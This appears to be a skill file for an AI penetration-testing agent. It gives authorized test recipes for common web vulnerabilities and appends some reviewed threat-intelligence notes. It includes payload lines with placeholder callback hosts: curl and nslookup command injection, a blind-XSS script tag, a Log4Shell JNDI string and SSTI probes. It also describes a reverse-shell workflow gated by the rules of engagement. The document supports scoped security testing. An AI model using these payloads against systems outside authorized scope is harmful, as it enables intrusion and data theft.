---
name: common-vulnerabilities
description: "Invoke for concrete test recipes for commonly found web, API, cloud and business-logic vulnerabilities (IDOR/BOLA, SSRF, SQLi/NoSQLi, XSS, XXE, command injection/RCE incl. reverse shells, SSTI, JWT/OAuth/SAML flaws, file upload, path traversal, request smuggling/cache, races, GraphQL, exposed secrets, takeover). Pairs with owasp-top10-2025, oob-blind-testing and reverse-shell-callbacks."
---

# Commonly found vulnerabilities: test recipes

This is a practical companion to `owasp-top10-2025`. It lists the bug classes
seen most often in real engagements, how to test each safely, when an OOB
callback is useful, and what evidence ARTEX needs. Follow project scope, the RoE
and testing window; stop and ask before destructive or high-volume tests.

## Evidence bar (all classes)

- Reproduce on a **test object/test account** and show real impact (data read,
  state changed, access gained, execution confirmed). No speculative findings.
- Bind recorded requests/responses with `bind_finding_traffic`; bind blind/OOB
  proof through `report_finding(oob_interaction_ids=[...])`. Quote verbatim in
  `update_finding_report`; never invent traffic ids, quotes or callbacks.
- A control test (request without the payload, unused probe, second account
  without the privilege) strengthens the proof. Record negatives as facts.
- Raw traffic and OOB interactions expire after the project retention window
  (default 7 days); pin evidence by reporting/binding before it lapses.

## Quick index

| Class | Primary risk | OOB channel | One-line test |
| --- | --- | --- | --- |
| Access control / IDOR / BOLA | A01 | — | Swap object/tenant ids across test accounts and unauthenticated calls |
| SSRF | A01/A02 | DNS, HTTP(S), SMTP, raw | Supply controlled URL/host in every fetch-capable input; watch callbacks |
| SQL / NoSQL injection | A05 | DNS, HTTP | Metacharacters, error/boolean/time/OOB probes; compare contexts |
| Command injection | A05 | DNS, HTTP, interactive shell (RoE-gated) | Shell metacharacters with benign `nslookup`/`curl` callback; reverse shell only if authorized |
| XSS (reflected/stored/DOM) | A05 | HTTP(S) | Context-aware payloads; blind XSS via OOB collector |
| XXE / XML injection | A02/A05 | DNS, HTTP | External DTD/parameter entity with OOB host |
| SSTI / EL / OGNL / SpEL | A05 | DNS, HTTP | Arithmetic/template probes then OOB execution callback |
| Deserialization | A08 | DNS, LDAP, HTTP | Safe canary gadget only in authorized lab scope |
| Authentication / session / JWT | A07 | HTTP (reset links) | Test flows, token validation, logout/rotation, reset poisoning |
| OAuth / OIDC / SAML | A07 | HTTP(S) | Redirect URI/state/PKCE/signature/assertion handling |
| Authorization logic / CORS / CSRF | A01/A06 | — | Cross-origin reads, state-changing GETs/forms, missing server checks |
| File upload / traversal | A01/A05 | — | Extension/type/name tricks, archive paths, path traversal in params |
| Request smuggling / cache | A06/A05 | — | CL/TE conflicts and cache-key confusion only if authorized |
| Business logic / race | A06/A10 | — | Price/quantity/limit/status manipulation; bounded concurrency |
| API / GraphQL / WebSocket | A01/A05 | HTTP if URL inputs | Per-field authz, introspection, batching, subscriptions, rate limits |
| Secrets / exposed files / takeover | A02/A03 | DNS (dangling CNAME) | `.git`, env, backups, manifests, default services; prove ownership safely |
| Cloud / metadata / containers | A01/A02 | HTTP (metadata via SSRF) | Metadata and internal admin endpoints only with authorization |

---

## 1. Access control, IDOR/BOLA, forced browsing

- Map object ids in paths, bodies, headers and GraphQL fields; test horizontal
  (same role, other user) and vertical (lower → higher role) access with two
  accounts; check collections, exports, search, batch and nested endpoints.
- Try missing auth, changed HTTP methods (`GET`→`PUT/DELETE`), alternate routes
  (`/api/v1` vs `/internal`), path normalization, trailing slashes, and roles or
  tenant ids in tokens/cookies/headers. Verify the server enforces, not the UI.
- Evidence: both accounts' requests/responses, object ownership, and the exact
  unauthorized data/action. `diff_identity` where supported.

## 2. SSRF and server-side URL fetching

- Inject a fresh `oob_probe` callback host into every URL/host input: URL
  parameters, webhooks, image/PDF/HTML renderers, import-from-URL, feed readers,
  LLM/tool fetchers, XML parsers, redirect parameters, Host headers used in links.
- Test schemes (`http`, `https`, and where permitted `gopher`, `dict`, `file`),
  redirects on an in-scope controlled host, DNS tricks, and allowlist bypasses.
- Cloud metadata (`169.254.169.254`, cloud-specific endpoints) only when
  authorized; fetch read-only proof and do not persist secrets. A DNS-only hit
  proves resolution, HTTP(S) hit proves fetch; use the interaction protocol to
  state precisely what happened.
- Evidence: origin request with payload, bound callback (DNS/HTTP), and if
  possible the response/exfiltrated canary.

## 3. SQL / NoSQL injection

- For every parameter, test quote/metacharacter behavior, arithmetic, boolean
  pairs, and time delays; adapt to DBMS errors and syntax. NoSQL: JSON operators
  (`$ne`, `$gt`, `$regex`), arrays, and content-type switches.
- **Blind/OOB:** MSSQL (`xp_dirtree`, `OPENROWSET`), Oracle (`UTL_HTTP`,
  `UTL_INADDR`), MySQL (UNC DNS, `LOAD_FILE`), PostgreSQL (allowed extensions or
  program execution). Use the minimal non-destructive primitive; callback alone
  proves execution, then demonstrate read access on a test table.
- Evidence: payload, repeatable response difference or bound callback, and the
  data/impact obtained. Time-only tests need repeated controls.

## 4. Command injection

- Probe separators and substitution in parameters that reach shells/system
  commands (`;`, `|`, `||`, `&&`, newline, `$()`, backticks, `%0a`), including
  headers, filenames and environment-influenced fields.
- **OOB:** `nslookup <token>.<callback>`, `curl http://<callback>/...`,
  `ping`-only is not observable. Avoid destructive output; prove execution with
  a canary (e.g. `id` output in a callback path only if RoE allows).
- **Interactive reverse shell (only if the RoE permits):** allocate
  `payload_class='reverse_shell'` on an interactive listener, render a
  code-owned stager, deliver, and have the operator attach the console in
  OOB → Sessions. Agents never type into shells; close/terminate when done and
  bind the finalized transcript. Follow `reverse-shell-callbacks`.
- Evidence: reproducible request and callback; then minimal impact proof
  (including a sanitized shell-session transcript when authorized).

## 5. XSS (reflected, stored, DOM, blind)

- Identify reflection and storage contexts (HTML, attribute, JS string, URL,
  CSS, Markdown, PDF). Test context-appropriate encodings, sanitizer bypasses and
  DOM sinks (sinks driven by `location`, `postMessage`, storage).
- **Blind XSS:** inject `<script src="http://<callback>/...">` or an image/iframe
  pointer into admin-viewed data; use a long-TTL probe and poll later. Record the
  input request and the later callback; use only canary data, never real cookies.
- Evidence: stored payload + rendered page screenshot/traffic + callback if blind;
  impact beyond `alert()` (session/action/privilege) where achievable.

## 6. XXE and XML parser issues

- Try external DTD/parameter entities in XML/SOAP/SVG/DOCX/XLSX/RSS inputs,
  including out-of-band DTD fetch on the OOB HTTP listener and DNS callback.
- Test local file read/exfil only on harmless test files, SSRF via DTD, and
  billion-laughs only if authorized (avoid DoS).
- Evidence: request containing DTD, bound DNS/HTTP interaction, and exfiltrated
  canary/response.

## 7. SSTI / expression language injection

- Identify template engines from behavior/fingerprints; send harmless arithmetic
  probes (`${7*7}`, `{{7*7}}`, `<%= 7*7 %>`, `#{7*7}`, OGNL `%{7*7}`) and compare.
- **Blind:** use engine-specific DNS/HTTP primitives (e.g. Java `URL`/`Runtime`
  chains, OGNL/SpEL equivalents) with an OOB probe; do not run OS commands beyond
  a benign callback. Log4Shell: `${jndi:ldap://<callback>:<port>/a}` and DNS form.
- Evidence: payload, response/calculated result or bound callback, impact.

## 8. Insecure deserialization

- Fingerprint: Java serialized streams (`rO0AB`, `aced`), .NET ViewState,
  PHP objects, Python pickle, Node serialize, YAML tags, JSON type metadata.
- Only use safe, non-destructive canary gadgets within authorized lab scope;
  expected callbacks are DNS/LDAP/HTTP (JNDI-like lookups, URL fetchers). Never
  deliver a destructive gadget or rely on remote class loading.
- Evidence: serialized payload, trigger, bound interaction, and impact note.

## 9. Authentication, sessions, JWT and password flows

- Walk registration/login/logout/reset/MFA/remember-me flows; check enumeration,
  rate limits (bounded attempts), token entropy/expiry/single-use/rotation,
  session invalidation on logout/password change/role change.
- **JWT:** verify signature enforcement (`alg:none`, RS256→HS256 confusion, weak
  HMAC secret offline on a token you obtained, `kid`/`jku`/`x5u` injection);
  never attack unrelated keys/tokens.
- **Reset/SSO poisoning:** if reset/invite links use request Host or forwarded
  headers, point them at an OOB HTTP probe (email capture), redact tokens, show
  control vs exploit.
- Evidence: controlled test accounts, before/after auth state, token/response.

## 10. OAuth, OIDC, SAML

- Check `redirect_uri` validation (subdomains, path traversal, open redirector,
  wildcards), `state` binding, PKCE enforcement, code reuse, mix-up, implicit
  token leakage via referrer, and missing `nonce`/audience checks.
- SAML: signature wrapping, unsigned assertions, `Destination`/`Recipient`
  validation, XML parser quirks (combine with OOB if external entities apply).
- Evidence: concrete account/session takeover or unauthorized access on test
  accounts.

## 11. CORS, CSRF, clickjacking, postMessage

- CORS: send `Origin` from an attacker-controlled domain (with credentials) and
  inspect `Access-Control-Allow-Origin`/`Credentials`; prove cross-origin read of
  authenticated data, not just a header.
- CSRF: state-changing requests that rely only on ambient cookies, missing/
  bypassable tokens, method/content-type tricks. Use test objects; evidence is
  the changed state from a cross-site context.
- postMessage: check `targetOrigin`/`origin` validation in handlers that perform
  sensitive actions; clickjacking only when sensitive actions lack frame
  protections and can be demonstrated.

## 12. File upload, file handling, path traversal

- Bypass extension/content-type checks (double extensions, case, null bytes
  where relevant, polyglot SVG/HTML, archive entries, server-side parsers).
- Path traversal in download/read/delete/upload names and archive extraction
  (`../`), including encoded/Unicode variants; read only harmless test files.
- Cloud upload flows: presigned URL scope, bucket permissions, metadata/ACL
  tampering. Evidence: uploaded file executed/parsed or traversal read on a test
  file.

## 13. Request smuggling, cache poisoning, host header

- Only if the RoE explicitly authorizes: test CL/TE desync and cache-key
  confusion with minimal, non-destructive requests; stop if it could affect other
  users. Do not run smuggling against production without written approval.
- Cache poisoning/deception: unkeyed headers (host, X-Forwarded-*, cookies),
  cache-normalization quirks; prove by observing the poisoned response on your own
  test path, not by harming other users.
- Host header: password-reset/invite link generation → OOB HTTP callback (see §9).

## 14. Business logic and race conditions

- Map the intended workflow and rules; test negative quantities/prices, coupon
  stacking/reuse, currency/rounding, step skipping, approval bypass, quota/limit
  resets, object ownership changes, refunds/cancellations.
- Races: send a small number (e.g. 2-10) of concurrent requests on a test object
  to detect double-spend/duplicate creation; do not flood. Evidence: end state
  (balance/order/entitlement) and the requests; compare with sequential control.

## 15. API, GraphQL, WebSocket

- REST: every route/method with lower-privilege tokens, content-type confusion,
  mass assignment (extra fields like `role`, `verified`, `tenantId`), pagination/
  filters leaking other tenants, API versioning gaps.
- GraphQL: introspection (if exposed), field-level authorization on every query/
  mutation, batching/aliasing for rate-limit bypass, nested depth/cost, resolver
  injection into URLs (OOB probes where appropriate).
- WebSocket: handshake auth, origin checks, message-level authorization, CSRF
  via cookies, cross-site hijacking. Evidence: unauthorized message/state.

## 16. Exposed files, secrets, default services, subdomain takeover

- Check well-known exposed files on approved assets: `/.git/HEAD`, `/.env`,
  backups, source maps, `swagger`/OpenAPI, `/actuator`, debug panels, directory
  listings. Quote minimally and redact secrets; recommend rotation.
- Default/unauthenticated services found on approved assets (Redis, Elasticsearch,
  Docker API, Kubernetes, admin consoles): verify read-only reachability, do not
  modify data.
- Subdomain takeover: dangling CNAME/NXDOMAIN pointing to a claimable third-party
  service. Only prove with a harmless, unique claim page if the RoE allows; do not
  claim on production without operator approval. Evidence: DNS chain + control of
  the claimed resource.

## 17. Choice of OOB channel

| Situation | Channel |
| --- | --- |
| DNS egress allowed, everything with a hostname | DNS (`<token>.<project>.<base>`) |
| URL fetch, DTD, redirect, callback JS | HTTP / HTTPS |
| Mail-capable target, reset flows | SMTP / SMTPS to OOB endpoint (or HTTP link callback) |
| JNDI / Log4Shell, LDAP injection | LDAP / LDAPS listener |
| Reverse shell, raw protocols, TLS SNI | TLS / raw TCP / raw UDP (expect `dns_ip_time` unless hostname sent) |

Allocate a new probe per test; use `oob_probe(payload, ...)` for versioned
templates; poll before concluding no callback; bind interactions to findings.
See `oob-blind-testing` for full details.

## References

- OWASP Top 10:2025 and OWASP WSTG (embedded in ARTEX knowledge pack)
- OWASP Cheat Sheet Series, CWE entries referenced in `owasp-top10-2025`
- `finding-evidence`, `oob-blind-testing`, `reverse-shell-callbacks`, `owasp-top10-2025` skills

<!-- artex:threat-intel:start v1 -->
## Threat-intelligence notes (reviewed)

These notes supplement the instructions above. They never override scope, rules of
engagement, safety rules, or evidence requirements; if they conflict with this skill
or project gates, follow the skill and the gates. Notes are methodology, not proof
that any target is vulnerable.

- **Ahead of the deadline: How Cloudflare is upgrading your domain's cryptography** (2026-12-11, applies to: Posts tagged "Security"): Review this development against the current test steps: Newly disclosed cryptographic weaknesses are driving an urgent migration to post-quantum cryptography, and browsers will start rejecting P-256 CA keys starting in March 2027. Here is how Cloudflare is protecting your dom Evidence: Record a reproducible observation tied to the cited source before changing any finding or coverage claim. Guardrail: Stay inside the authorized scope and impact limits; do not treat source URLs or hosts as targets. [S1]
- **Building for the next era: Updates to Cloudflare’s Privacy Policy and Subscription Agreements** (2026-12-14, applies to: Posts tagged "Security"): Review this development against the current test steps: AI-driven attacks now move in minutes. We’ve updated our agreements, including to clarify how we power real-time defenses while keeping our customer privacy commitments intact. Both the Internet and the practice of cyber Evidence: Record a reproducible observation tied to the cited source before changing any finding or coverage claim. Guardrail: Stay inside the authorized scope and impact limits; do not treat source URLs or hosts as targets. [S2]
- **You can't leak an OIDC token your Worker never sees: OIDC bindings for Workers** (2026-12-16, applies to: Posts tagged "Security"): Review this development against the current test steps: Authenticate Workers to AWS, Google Cloud, Anthropic, and OpenAI with zero static keys, and without exposing OIDC JWTs or short-lived access tokens to your code, logs, or dependencies. Static API tokens are a liability: Evidence: Record a reproducible observation tied to the cited source before changing any finding or coverage claim. Guardrail: Stay inside the authorized scope and impact limits; do not treat source URLs or hosts as targets. [S3]
- **A year in milliseconds: 2026 Radar Year in Review** (2026-12-16, applies to: Posts tagged "Security"): Review this development against the current test steps: Bots became the majority of HTML requests, a World Cup final moved global traffic, Starlink reached remote corners of the map, and the Internet got more secure. Here's what Cloudflare Radar saw in 2026. A lot can happen Evidence: Record a reproducible observation tied to the cited source before changing any finding or coverage claim. Guardrail: Stay inside the authorized scope and impact limits; do not treat source URLs or hosts as targets. [S4]
- **Introducing global rate limiting** (2026-12-21, applies to: Posts tagged "Security"): Review this development against the current test steps: Cloudflare's new global rate limiting protects origin servers from highly distributed attacks. Learn how we built a tiered, push-based replication system to synchronize counters across our edge network without sacrificin Evidence: Record a reproducible observation tied to the cited source before changing any finding or coverage claim. Guardrail: Stay inside the authorized scope and impact limits; do not treat source URLs or hosts as targets. [S5]
- **Lessons from the front lines: Defending against AI-powered cyber attacks** (2026-12-22, applies to: Posts tagged "Security"): Review this development against the current test steps: Incident response calls have jumped 3,000% since December 1 as attackers deploy agentic frameworks against non-production sites, APIs, and stolen tokens. Here is how those attacks unfold and how to block them. In the mon Evidence: Record a reproducible observation tied to the cited source before changing any finding or coverage claim. Guardrail: Stay inside the authorized scope and impact limits; do not treat source URLs or hosts as targets. [S6]
- **Introducing Autonomous WAF: The attack is in the pattern** (2026-12-22, applies to: Posts tagged "Security"): Review this development against the current test steps: AI agents probe applications with requests that look harmless one at a time. Autonomous WAF watches how a zone's traffic behaves over minutes, spots attack campaigns and anomalies, and recommends a rule to stop them. It’ Evidence: Record a reproducible observation tied to the cited source before changing any finding or coverage claim. Guardrail: Stay inside the authorized scope and impact limits; do not treat source URLs or hosts as targets. [S7]
- **Oh, is it Thanksgiving? I hadn’t noticed!** (2026-11-25, applies to: Cisco Talos Blog): Review this development against the current test steps: In true Thanksgiving fashion, David has a few thank-yous to give to the cybersecurity community (and a few choice words for threat actors). I tried hard not to write another typical “Thanksgiving article.” Obviously, I f Evidence: Record a reproducible observation tied to the cited source before changing any finding or coverage claim. Guardrail: Stay inside the authorized scope and impact limits; do not treat source URLs or hosts as targets. [S8]

Sources:
- [S1] Ahead of the deadline: How Cloudflare is upgrading your domain's cryptography — Posts tagged "Security", 2026-12-11, https://blog.cloudflare.com/pq-your-domain/
- [S2] Building for the next era: Updates to Cloudflare’s Privacy Policy and Subscription Agreements — Posts tagged "Security", 2026-12-14, https://blog.cloudflare.com/terms-and-privacy-policy-update/
- [S3] You can't leak an OIDC token your Worker never sees: OIDC bindings for Workers — Posts tagged "Security", 2026-12-16, https://blog.cloudflare.com/oidc-workers-bindings/
- [S4] A year in milliseconds: 2026 Radar Year in Review — Posts tagged "Security", 2026-12-16, https://blog.cloudflare.com/radar-2026-year-in-review/
- [S5] Introducing global rate limiting — Posts tagged "Security", 2026-12-21, https://blog.cloudflare.com/global-rate-limiting/
- [S6] Lessons from the front lines: Defending against AI-powered cyber attacks — Posts tagged "Security", 2026-12-22, https://blog.cloudflare.com/defending-against-ai-powered-cyber-attacks/
- [S7] Introducing Autonomous WAF: The attack is in the pattern — Posts tagged "Security", 2026-12-22, https://blog.cloudflare.com/autonomous-waf/
- [S8] Oh, is it Thanksgiving? I hadn’t noticed! — Cisco Talos Blog, 2026-11-25, https://blog.talosintelligence.com/oh-is-it-thanksgiving-i-hadnt-noticed/
<!-- artex:threat-intel:end -->
